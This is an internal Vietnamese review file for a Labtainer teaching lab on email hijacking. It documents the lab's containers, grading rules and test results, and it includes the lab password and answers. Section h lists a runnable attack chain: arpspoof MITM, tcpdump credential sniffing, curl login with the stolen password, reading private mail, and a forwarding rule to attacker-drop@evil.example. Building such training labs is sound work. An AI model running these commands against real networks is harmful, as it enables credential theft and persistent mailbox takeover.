# BẰNG CHỨNG RÀ SOÁT — Bài Email Hijacking (`web-attk-email-hijacking`)

> File nội bộ phục vụ viết báo cáo. CHỨA PASSWORD/ĐÁP ÁN LAB — KHÔNG commit lên GitHub.
> Ngày rà soát (bản forwarding): 2026-10-13. Máy build: Omarchy 4.0.4 (kernel 7.2.5-3-omarchy), Docker 29.7.2.
> Labtainer: branch `master` commit `c257905`, `framework_version = 3`.
> Bản này thay thế bản evidence trước (3 tag) — lab nay có 4 tag sau khi bổ sung Forwarding Rule Persistence.

---

## 1. RÀ CHUẨN (6 điểm tham chiếu từ bài Account Hijacking)

| # | Điểm chuẩn | Kết quả | Chi tiết |
|---|---|---|---|
| 1 | Đúng 2 container: attacker (172.26.0.3) + victim-* (172.26.0.2), LAB_NET 172.26.0.0/24, base `labtainers/labtainer.network2` | **LỆCH (container) / ĐẠT (mạng)** | Lab có **3 container** (thêm `victim` 172.26.0.4). Lý do kỹ thuật bắt buộc: sniff cần một speaker plaintext độc lập — traffic localhost không bao giờ ra wire nên không thể gộp victim vào victim-mail. Base image: ĐẠT (cả 3 container đều `FROM $registry/labtainer.network2`). Mạng/IP: `LAB_NET 172.26.0.0/24`, victim-mail `.2`, attacker `.3`, victim `.4` — ĐẠT. |
| 2 | Checkwork chấm trên AUDIT LOG PHÍA SERVER, log ngoài `/home/<user>` | **ĐẠT 3/4 + NGOẠI LỆ có lý do 1/4** | `mailbox_login`, `email_hijacked`, `forwarding_rule_set`: ĐẠT (log `/var/log/victim-mail/mail.log`). `credential_discovered`: NGOẠI LỆ — evidence là file capture `/tmp/output.txt` trên attacker (ngoài HOME nên collector nuốt được), vì không có sự kiện server-side nào chứng minh "đã sniff". File này chỉ có được bằng hành động capture thật, `echo` flag không qua được (đã kiểm chứng). |
| 3 | Mỗi bước = 1 Result Tag, kiểu CONTAINS, khớp dòng log có `src=172.26.0.3` | **ĐẠT** | 4 tag CONTAINS; 3 tag server-side khớp đúng `src=172.26.0.3`. Tag capture khớp chuỗi password trong file (không có src — bản chất file local). |
| 4 | Flag hậu tố ngẫu nhiên, sinh lại mỗi reset | **ĐẠT** | `EMAIL_HIJACK_SUCCESS_` + `secrets.token_hex(3)` sinh lúc tạo DB; kiểm chứng qua nhiều vòng: `93321c` → `366a90` → `424c6b` → `6ffe96` → `19d0a5` → `a3ef1d`. Full flag không xuất hiện trong source. |
| 5 | start.config: LAB_NET, GRADE_CONTAINER = victim container, registry = taamne | **ĐẠT** | `GRADE_CONTAINER victim-mail`, `REGISTRY taamne`, `LAB_NET 172.26.0.0/24`. |
| 6 | Phân phối Docker Hub (taamne) + GitHub imodule | **ĐẠT, ĐÃ PUSH THẬT** | 3 repo trên hub (mục i), `imodule_web-attk-email-hijacking.tar` (19510 bytes) trên GitHub. |

### 1.1. THAY ĐỔI đợt bổ sung Forwarding (ghi rõ)

1. `victim-mail/webapp/mail.py`: thêm bảng `forwarding_rules(user, target_address, created_at)`; thêm `POST /forward` (lưu/ghi đè rule, user lấy từ session — KHÔNG từ body) và `GET /settings/forwarding` (đọc rule); cả hai đòi session hợp lệ (không → redirect login, không ghi log). Không có SMTP thật — graded event là việc thiết lập rule, persist trong SQLite (sống qua logout/login).
2. Log: `FORWARD_RULE_SET user=<user> src=<ip> target=<target>`. LƯU Ý LỆCH NHỎ so với spec nhận được (spec ghi thứ tự `user target src`): đảo `src` lên trước `target` để pattern CONTAINS `FORWARD_RULE_SET user=victim src=172.26.0.3` khớp được — giữ đủ 3 trường, đúng style các dòng log khác (`MAILBOX_LOGIN_SUCCESS user=%s src=%s`). Lần đầu chạy với thứ tự cũ cho đúng 7Y+1N (`forwarding_rule_set` N) — bằng chứng spec gốc mâu thuẫn nội tại, đã xử lý và re-test toàn Y.
3. `instr_config/results.config`: thêm `forwarding_rule_set = victim-mail:/var/log/victim-mail/mail.log : CONTAINS : FORWARD_RULE_SET user=victim src=172.26.0.3`; `goals.config`: thêm `forwarding_ok`.
4. `attacker/instructions.txt` + `docs/read_first.txt` + README GitHub: thêm bước forward/verify (kèm lệnh curl mẫu dùng cookie jar của chính sinh viên).
5. Rebuild + repush image victim-mail (code đổi) và attacker (instructions đổi); victim giữ nguyên. Không đụng Account/Token lab.

### 1.2. Đề xuất CHƯA làm (cần duyệt riêng)

- Gộp `victim` thành 2 container: **không khả thi** với thiết kế sniff — đề xuất giữ 3, ghi rõ trong báo cáo.
- Password static trong repo + script victim chứa password → hardening `HASH_REPLACE` sau.

---

## 2. THÔNG TIN ĐIỀN BÁO CÁO

### a. Định danh

- Labname: `web-attk-email-hijacking`
- Containers: `attacker` (172.26.0.3), `victim-mail` (172.26.0.2), `victim` (172.26.0.4); USER `ubuntu` cả 3
- Base image: `labtainers/labtainer.network2` (Ubuntu 20.04.2 LTS bên trong)
- Dải mạng: `LAB_NET 172.26.0.0/24`, gateway 172.26.0.1

### b. Chuỗi tấn công (đúng source, không bịa)

1. **Credential Sniffing (MITM + plaintext)**: bật `ip_forward`, `arpspoof` 2 chiều victim↔victim-mail, `tcpdump -A port 2323` lưu vào `/tmp/output.txt`, `grep` ra password mailbox victim.
2. **Mailbox Access**: `POST /login` bằng credential sniff được → session cookie.
3. **Mail Exfiltration**: `GET /message?id=2` đọc mail riêng (payroll token = flag).
4. **(Mở rộng)** `POST /send` gửi mail mạo danh victim.
5. **Forwarding Rule Persistence**: `POST /forward` với `target=<địa chỉ attacker>` (session victim) → rule lưu SQLite, log server-side; `GET /settings/forwarding` đọc lại xác nhận; rule sống qua logout/login (duy trì kiểm soát, không chỉ đọc trộm một lần).

### c. Bảng kiến trúc

| Container | Địa chỉ | Thành phần chính | Vai trò |
|---|---|---|---|
| attacker | 172.26.0.3 | `curl`, `tcpdump 4.9.3`, `telnet`, `dsniff(arpspoof) 2.4b1`, `iproute2`, `python3`; `instructions.txt` | Máy sinh viên: MITM → sniff → exploit → forward |
| victim-mail | 172.26.0.2 | Flask 1.1.1 `webapp/mail.py` (:8000: login/inbox/message/send/logout/**forward/settings**) + `webapp/legacy_auth.py` TCP plaintext (:2323) + SQLite `mail.db` (users/mails/**forwarding_rules**); systemd units `victim-webmail`, `victim-legacy`; log `/var/log/victim-mail/mail.log` | Mục tiêu: webmail + dịch vụ legacy + rule store |
| victim | 172.26.0.4 | `vcheck.sh` (vòng lặp `/dev/tcp` login plaintext mỗi ~25s); systemd unit `vcheck` | Nhân viên mô phỏng: "người nói plaintext" để sniff |

### d. Bảng Result Tag (trích nguyên văn results.config)

| Tag | Container | File log | Field Type | Field ID (dòng log khớp) | Timestamp Type |
|---|---|---|---|---|---|
| `credential_discovered` | attacker | `/tmp/output.txt` | CONTAINS | `Vict1m_Mail!2026` | File |
| `mailbox_login` | victim-mail | `/var/log/victim-mail/mail.log` | CONTAINS | `MAILBOX_LOGIN_SUCCESS user=victim src=172.26.0.3` | File |
| `email_hijacked` | victim-mail | `/var/log/victim-mail/mail.log` | CONTAINS | `EMAIL_READ id=2 user=victim src=172.26.0.3 status=200` | File |
| `forwarding_rule_set` | victim-mail | `/var/log/victim-mail/mail.log` | CONTAINS | `FORWARD_RULE_SET user=victim src=172.26.0.3` | File |

- `credential_discovered` ↔ bước 1 (file capture chứa password chứng minh đã sniff trúng phiên login thật).
- `mailbox_login` ↔ bước 2 (server ghi login victim từ IP attacker).
- `email_hijacked` ↔ bước 3 (server ghi mail riêng id=2 được đọc bởi session victim từ IP attacker).
- `forwarding_rule_set` ↔ bước 5 (server ghi rule forward của victim từ IP attacker — bằng chứng duy trì kiểm soát).
- Goals tương ứng: `credential_ok`, `mailbox_login_ok`, `email_hijacked_ok`, `forwarding_ok` (`matchany : string_equal : <tag> : answer=True`).

### e. Endpoint/API + cơ chế bí mật

- Webmail: `GET /`, `GET/POST /login` (401 khi sai), `GET /inbox`, `GET /message?id=` (403 khi đọc mail người khác), `POST /send`, `POST /logout`.
- **Mới**: `POST /forward` (body `target=<địa chỉ>`, đòi session; user lấy từ session — chống tự khai user khác; thiếu target → 400; không session → redirect login, không ghi log) và `GET /settings/forwarding` (trả rule hiện tại của user trong session; không session → redirect).
- Legacy TCP 2323: banner → `login:` → `Password:` → `OK. INBOX: N messages.` / `ERR.` (plaintext hoàn toàn).
- Users DB: `victim / Vict1m_Mail!2026` (employee), `attacker / att4cker_Mail!2026` (guest). Mail victim id=2 subject `Private: payroll token`.
- Sinh flag: `init_db()` khi DB chưa tồn tại: `"EMAIL_HIJACK_SUCCESS_" + secrets.token_hex(3)`; recreate container là mất DB → sinh mới. Giá trị mẫu thực tế: `424c6b`, `6ffe96`, `19d0a5`, `a3ef1d` (mỗi vòng khác nhau).
- Hành vi rule khi reset: rule nằm trong SQLite cùng DB → **reset (recreate container) xóa rule** (đúng semantics "làm lại từ đầu"); logout/login thường thì rule còn (đã kiểm chứng) — không có cơ chế victim đổi mật khẩu trong lab này.

### f. Dockerfile + package

- attacker (`Dockerfile.web-attk-email-hijacking.attacker.student`): `FROM $registry/labtainer.network2` + `RUN ... curl tcpdump telnet dsniff iproute2 python3 procps ...` (+ sed loại repo canonical IPv6-only).
- victim-mail: `FROM $registry/labtainer.network2` + `RUN ... python3 python3-flask sqlite3 curl procps ...`.
- victim: template gốc, không cài thêm (dùng bash `/dev/tcp` + coreutils có sẵn).
- Phiên bản đã kiểm chứng trong container: OS Ubuntu 20.04.2 LTS, Python 3.8.5, Flask 1.1.1, curl 7.68.0-1ubuntu2.25, tcpdump 4.9.3, dsniff 2.4b1+debian-29, telnet 0.17-41.2build1. Framework Labtainer 3, Docker host 29.7.2.

### g. start.config + cây thư mục

```ini
GLOBAL_SETTINGS
	GRADE_CONTAINER victim-mail
	HOST_HOME_XFER seed_dir/
	LAB_MASTER_SEED web-attk-email-hijacking_master_seed_v1
	REGISTRY taamne
NETWORK LAB_NET
	MASK 172.26.0.0/24
	GATEWAY 172.26.0.1
CONTAINER victim-mail
	USER ubuntu
	LAB_NET 172.26.0.2
CONTAINER attacker
	USER ubuntu
	LAB_NET 172.26.0.3
CONTAINER victim
	USER ubuntu
	LAB_NET 172.26.0.4
```

Cây thư mục (source, đã loại build artifact):
`attacker/{_bin/fixlocal.sh, instructions.txt, _system/...}`, `victim/{vcheck.sh, _bin/fixlocal.sh, _system/...}`,
`victim-mail/{webapp/{mail.py, legacy_auth.py}, _bin/fixlocal.sh, _system/{etc/{login.defs, securetty, systemd/system/{victim-webmail.service, victim-legacy.service}}}}`,
`config/{start.config, parameter.config, about.txt, keywords.txt}`, `dockerfiles/{Dockerfile...attacker/victim-mail/victim.student}`,
`instr_config/{results.config, goals.config, pregrade.sh}`, `docs/read_first.txt`.

### h. Chuỗi lệnh người thực hành (copy chạy được)

```bash
cd ~/labtainer/labtainer-student
imodule https://github.com/Taamne/tamdtt-hijacking/raw/main/email-hijacking/imodule_web-attk-email-hijacking.tar
labtainer -q web-attk-email-hijacking
# --- trong terminal attacker (docker exec -it -u ubuntu <attacker> bash nếu không thấy terminal tự mở) ---
sudo sysctl -w net.ipv4.ip_forward=1
sudo arpspoof -i eth0 -t 172.26.0.4 172.26.0.2 &
sudo arpspoof -i eth0 -t 172.26.0.2 172.26.0.4 &
sudo tcpdump -i eth0 -A -c 400 port 2323 > /tmp/output.txt
grep -a -i password /tmp/output.txt        # lấy password victim
curl -c /tmp/m.jar -d 'username=victim&password=Vict1m_Mail!2026' http://victim-mail:8000/login
curl -b /tmp/m.jar "http://victim-mail:8000/message?id=2"   # đọc flag
curl -b /tmp/m.jar -d "target=attacker-drop@evil.example" http://victim-mail:8000/forward
curl -b /tmp/m.jar http://victim-mail:8000/settings/forwarding   # xác nhận rule
# --- chấm/đóng/làm lại (terminal host) ---
checkwork web-attk-email-hijacking
stoplab web-attk-email-hijacking
labtainer -q -r web-attk-email-hijacking
```

### i. Phân phối (ĐÃ PUSH THẬT)

- OS máy build: Omarchy 4.0.4; build ép classic (`DOCKER_BUILDKIT=0`, buildx tạo OCI index Labtainer không đọc được).
- Images (mỗi image 2 tag `:latest` + `:base_imagedce020738181`):
  `taamne/web-attk-email-hijacking.attacker.student`,
  `taamne/web-attk-email-hijacking.victim-mail.student`,
  `taamne/web-attk-email-hijacking.victim.student`
  (đợt này rebuild+repush victim-mail (code forward) và attacker (instructions); victim giữ nguyên.)
- Docker Hub: `https://hub.docker.com/u/taamne` (8 repo tổng cả 3 lab — đã verify).
- GitHub: `https://github.com/Taamne/tamdtt-hijacking` (branch `main`, commit `2aff59f`).
- Tạo imodule:
  `tar -czf imodule_web-attk-email-hijacking.tar --exclude='*.tar.gz' --exclude='home_tar' --exclude='sys_tar' --exclude='*-home_tar.list' --exclude='__pycache__' web-attk-email-hijacking`
  → 19510 bytes, đã test `imodule file://` cài identical + push GitHub thật.

---

## 3. KIỂM THỬ THỰC TẾ (output nguyên văn rút gọn)

| # | Ca | Lệnh | Output rút gọn | KQ |
|---|---|---|---|---|
| 1 | Build | `rebuild -f` (code forward + instructions mới) | `Started 3 containers, 3 completed initialization. Done.` | PASS |
| 2 | Start | `labtainer -q -r` sau dọn network | 3 containers Up | PASS |
| 3 | Kết nối | `curl .../login`, `hostname -I` | `172.26.0.2`, services `active/active`, web 200 | PASS |
| 4 | Login sai | `curl -d 'username=victim&password=NOPE' .../login` | `wrong:401` | PASS |
| 5 | Acc attacker không đọc mail victim | login attacker → `message?id=2` | `cross:403`, inbox 0 mail payroll | PASS |
| 6 | Sniff (MITM) | arpspoof 2 chiều + `tcpdump ... > /tmp/output.txt`, `grep -a -c Vict1m_Mail` | `4` (lần khác: `6`) | PASS |
| 7 | Login victim | `curl -d victim-cred .../login` | `login:302` | PASS |
| 8 | Đọc mail riêng | `curl .../message?id=2` | `EMAIL_HIJACK_SUCCESS_424c6b` (các vòng khác: `6ffe96`, `19d0a5`, `a3ef1d`) | PASS |
| 9 | Gửi mạo danh | `POST /send` | `Mail id 5 queued.` | PASS |
| 10 | Set forwarding rule | `POST /forward target=attacker-drop@evil.example` (session victim) | `forward:200`, `Forwarding updated ... victim ... attacker-drop@evil.example` | PASS |
| 11 | Đọc lại rule | `GET /settings/forwarding` | `Forward to: attacker-drop@evil.example` | PASS |
| 12 | Phủ định: forward không session | `POST /forward` không cookie | `nosess:302` (redirect login), không ghi log | PASS |
| 13 | Phủ định: forward session giả | cookie `auth=deadbeef...` | `fake:302`, không ghi log `FORWARD_RULE_SET` | PASS |
| 14 | Persistence | logout → login lại → `GET /settings/forwarding` | rule cũ vẫn còn | PASS |
| 15 | Checkwork đủ bước | `checkwork` | 8 dòng toàn `Y` (`credential_ok`, `mailbox_login_ok`, `email_hijacked_ok`, `forwarding_ok` + 4 tag) | PASS |
| 16 | Phủ định sau reset | `labtainer -r`, `echo` flag giả, fake-session forward, ghi log xuyên container (bị từ chối: `No such file`) | — | — |
| 17 | Checkwork sau cheat | `checkwork` | 8 dòng toàn `N` | PASS |
| 18 | CHỐNG GIAN LẬN | ca 16–17 (echo flag + session giả + ghi log xuyên container đều thất bại) | toàn `N` | PASS |
| 19 | Redo sau reset | sniff + login + read + forward lại | flag mới `19d0a5`, `checkwork` 8 dòng `Y` | PASS |
| 20 | Sinh viên sạch (pull hub) | xóa container+image local → `labtainer` pull 3×`Downloaded` → attack full → `checkwork` | flag mới `a3ef1d`, 8 dòng `Y` | PASS |
| 21 | stoplab | `stoplab` + `docker ps` | trống | PASS |
| + | Sống sau checkwork | `systemctl is-active` + curl sau checkwork | `active/active`, 200 (systemd units) | PASS |
| ! | Ca phát hiện spec mâu thuẫn | lần đầu chạy log `... user target src` với pattern `... user src` | 7Y+1N (`forwarding_rule_set` N) → đổi thứ tự log, re-test toàn Y | GHI NHẬN (đã xử lý) |

---

## 4. DANH SÁCH ẢNH CHỤP CHO BÁO CÁO

1. `config/start.config` (khối LAB_NET + 3 CONTAINER + REGISTRY taamne).
2. `instr_config/results.config` (4 rule; mở bằng text editor — labedit GUI chưa build trên máy dev, nội dung tương đương).
3. 3 Dockerfile (dòng FROM network2 + dòng apt packages).
4. `imodule <url-github>` + `labtainer` start thành công (3 containers Done).
5. arpspoof chạy + `tcpdump` capture + `grep` ra password trong `/tmp/output.txt`.
6. Login victim 302 + `message?id=2` hiện flag.
7. `POST /forward` thành công + `GET /settings/forwarding` hiện rule.
8. `checkwork` toàn Y (8 dòng).
9. Sau reset + cheat (session giả/echo): `checkwork` toàn N (8 dòng).
10. Docker Hub `taamne/` hiện 3 repo email + GitHub hiện `imodule_*.tar` mới.

---

## 5. ĐIỂM CÒN THIẾU / CHƯA XÁC MINH (trung thực)

1. **3 container vs chuẩn 2**: giữ nguyên vì lý do kỹ thuật (mục 1); cần 1 đoạn biện minh trong báo cáo.
2. Tag `credential_discovered` không server-side (ngoại lệ có lý do, mục 1).
3. Password static trong repo + script victim chứa password thật — hardening `HASH_REPLACE` để sau.
4. Không chạy đồng thời 2 lab (cùng tên network `LAB_NET` + subnet — xung đột đã kiểm chứng thực tế) — sinh viên chạy từng lab một.
5. `labedit` GUI chưa build (dùng CLI + file trực tiếp).
6. Không có SMTP thật nên rule forward chỉ ở mức "thiết lập + đọc lại", không demo mail thật sự được chuyển tiếp — đúng giới hạn đã duyệt trong spec (ghi rõ để tránh thầy hỏi).
7. Forgery log từ chính terminal victim-mail về lý thuyết qua được tag (kẻ tấn công có shell mọi container) — ngoài scope threat model (như mọi lab log-based); mọi vector từ phía attacker đều đã chặn và kiểm chứng.
